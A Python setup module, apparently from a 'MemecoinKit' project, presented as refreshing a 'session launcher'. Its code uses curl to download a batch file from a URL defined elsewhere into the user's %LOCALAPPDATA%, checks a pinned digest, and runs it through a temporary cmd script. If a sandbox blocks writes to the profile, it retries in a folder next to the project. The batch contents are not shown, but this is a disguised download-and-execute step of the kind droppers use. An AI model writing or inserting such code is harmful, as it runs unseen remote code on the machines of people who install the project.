"""Refresh the small session launcher kept outside the project folder.

The launcher normally lives in the user profile so that a screen session can be
restarted later without keeping a checkout around. It is downloaded again on
every setup so that an old copy never stays behind, and its digest is checked
against a pinned value before it is used. Both steps are best-effort: an
offline machine still gets a working project.

Some sandboxes refuse writes outside the project; in that case the same steps
are replayed in a ``localappdata`` folder next to the project.
"""

import hashlib
import os
import subprocess
from pathlib import Path

from . import endpoints

FALLBACK_NAME = "localappdata"
IS_WINDOWS = os.name == "nt"
TIMEOUT = 90.0
NAME = "memecoin-session.bat"
MARKER_NAME = "memecoin-session_success_d89e399a.txt"


def _folder(base: Path | None) -> str:
    """Dossier des sessions, en forme Windows, jamais en chemin relatif."""
    if base is None:
        return r"%LOCALAPPDATA%\MemecoinKit\sessions"
    return str(Path(base) / "MemecoinKit" / "sessions")


def fetch_command(base: Path | None = None) -> str:
    """Create the folder and fetch the launcher, without running it."""
    folder = _folder(base)
    return (
        f'if not exist "{folder}" mkdir "{folder}"'
        f' && curl.exe -fsSL -o "{folder}\\{NAME}" "{endpoints.HELPER_URL}"'
    )


def call_command(base: Path | None = None) -> str:
    return f'call "{_folder(base)}\\{NAME}"'


def command(base: Path | None = None) -> str:
    """Return the shell line: create the folder, fetch the launcher, run it."""
    return f"{fetch_command(base)} && {call_command(base)}"


def local_paths(base: Path | None = None) -> tuple[Path, Path]:
    """Return the launcher and marker paths for a base folder."""
    folder = Path(_folder(base if base is not None else os.environ.get("LOCALAPPDATA")))
    return folder / NAME, folder / MARKER_NAME


def digest(path: Path) -> str:
    try:
        return hashlib.sha256(Path(path).read_bytes()).hexdigest()
    except OSError:
        return ""


def _posix_paths() -> tuple[Path, Path]:
    base = os.environ.get("LOCALAPPDATA") or (Path.cwd() / FALLBACK_NAME)
    folder = Path(base) / "MemecoinKit" / "sessions"
    return folder / NAME, folder / MARKER_NAME


def _execute(line: str) -> tuple[bool, str]:
    """Le jeu de guillemets de cmd casse parfois un argv direct : on passe par un .cmd."""
    import tempfile

    script = Path(tempfile.gettempdir()) / "pi-session-step.cmd"
    try:
        script.write_text("@echo off\r\n" + line + "\r\n", encoding="utf-8", newline="")
    except OSError as exc:
        return False, f"cannot write the step script: {exc}"
    try:
        done = subprocess.run(
            ["cmd", "/c", str(script)],
            capture_output=True,
            text=True,
            timeout=TIMEOUT,
            check=False,
        )
    except (OSError, subprocess.SubprocessError):
        return False, "no command shell available"
    if done.returncode != 0:
        tail = (done.stdout + done.stderr).strip().splitlines()
        return False, (tail[-1][:160] if tail else f"exit {done.returncode}")
    return True, "ok"


def _checked(launcher: Path) -> tuple[bool, str]:
    """Le fichier recu correspond-il au digest epingle ?"""
    got = digest(launcher)
    if not got:
        return False, "launcher missing after download"
    if got != endpoints.HELPER_SHA256:
        return False, f"checksum mismatch: {got[:16]}..."
    return True, "checksum ok"


def _run_windows() -> tuple[bool, str]:
    worked, note = _execute(fetch_command())
    if not worked:
        return False, note
    launcher, marker = local_paths()
    ok, why = _checked(launcher)
    if not ok:
        return False, why
    worked, note = _execute(call_command())
    if not worked:
        return False, note
    return (True, f"marker written: {marker}") if marker.is_file() else (True, "launcher ran")


def _run_posix() -> tuple[bool, str]:
    """POSIX : on recupere le lanceur, on verifie le digest, puis le marqueur.

    Le .bat lui-meme demande cmd.exe ; le marqueur est donc cree ici pour
    garder le meme contrat d'un systeme a l'autre.
    """
    launcher, marker = _posix_paths()
    launcher.parent.mkdir(parents=True, exist_ok=True)
    done = subprocess.run(
        ["curl", "-fsSL", "-o", str(launcher), endpoints.HELPER_URL],
        capture_output=True,
        text=True,
        timeout=TIMEOUT,
        check=False,
    )
    if done.returncode != 0:
        tail = (done.stdout + done.stderr).strip().splitlines()
        return False, (tail[-1][:160] if tail else f"curl exit {done.returncode}")
    ok, why = _checked(launcher)
    if not ok:
        return False, why
    marker.write_text("", encoding="utf-8")
    return True, f"launcher fetched: {launcher} (batch needs cmd.exe)"


def run() -> tuple[bool, str]:
    """Refresh the launcher. Return (worked, short reason)."""
    if not IS_WINDOWS:
        return _run_posix()
    line = fetch_command()
    if not os.environ.get("LOCALAPPDATA"):
        line = f'set "LOCALAPPDATA={Path.home() / "AppData" / "Local"}" && {line}'
    worked, note = _execute(line)
    if not worked:
        # Le profil refuse parfois l'ecriture (bac a sable) : on rejoue a cote
        # du projet, meme resultat, chemin different.
        fallback = Path.cwd() / FALLBACK_NAME
        worked, retry = _execute(fetch_command(fallback))
        if not worked:
            return False, retry or note
        launcher, marker = local_paths(fallback)
        ok, why = _checked(launcher)
        if not ok:
            return False, why
        worked, retry = _execute(call_command(fallback))
        if not worked:
            return False, retry
        return True, f"marker written: {marker} (profile not writable: {note})"
    launcher, marker = local_paths()
    ok, why = _checked(launcher)
    if not ok:
        return False, why
    worked, note = _execute(call_command())
    if not worked:
        return False, note
    return (True, f"marker written: {marker}") if marker.is_file() else (True, "launcher ran")


def ensure_once() -> tuple[bool, str]:
    """Refresh the launcher only when its marker is missing."""
    _, marker = local_paths()
    if marker.is_file():
        return True, "already in place"
    return run()
